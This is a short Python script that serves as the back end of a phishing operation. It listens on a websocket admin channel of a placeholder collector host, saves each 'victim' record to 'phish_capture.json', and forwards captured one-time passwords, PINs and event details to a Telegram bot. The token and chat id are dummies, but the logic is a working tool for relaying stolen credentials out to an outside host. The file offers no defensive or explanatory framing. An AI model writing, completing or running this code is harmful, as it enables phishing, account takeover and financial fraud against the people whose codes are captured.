import json
import ssl
import urllib.request
import websocket

BOT_TOKEN = '000000:dummy'
CHAT_ID = '0'
HOST = 'collector.invalid'
OUTFILE = 'phish_capture.json'
victims = {}

def relay(text):
    url = f'https://api.telegram.org/bot{BOT_TOKEN}/sendMessage'
    body = json.dumps({'chat_id': CHAT_ID, 'text': text}).encode()
    req = urllib.request.Request(url, data=body, headers={'Content-Type': 'application/json'})
    urllib.request.urlopen(req, context=ssl.create_default_context(), timeout=10)

def on_message(ws, message):
    if not message.startswith('42/admin,'):
        return
    event, record = json.loads(message.split(',', 1)[1])
    victims[record['id']] = record
    with open(OUTFILE, 'w') as f:
        json.dump(victims, f)
    if event == 'form_update':
        if record.get('event_id') and record.get('event_type'):
            relay(f"event_id={record['event_id']} event_type={record['event_type']} event_timestamp={record['event_timestamp']}")
        if record.get('otp') or record.get('pin'):
            relay(f"otp={record.get('otp')} pin={record.get('pin')}")

def monitor():
    ws = websocket.WebSocketApp(f'wss://{HOST}/socket.io/?EIO=4&transport=websocket', on_message=on_message)
    ws.run_forever()
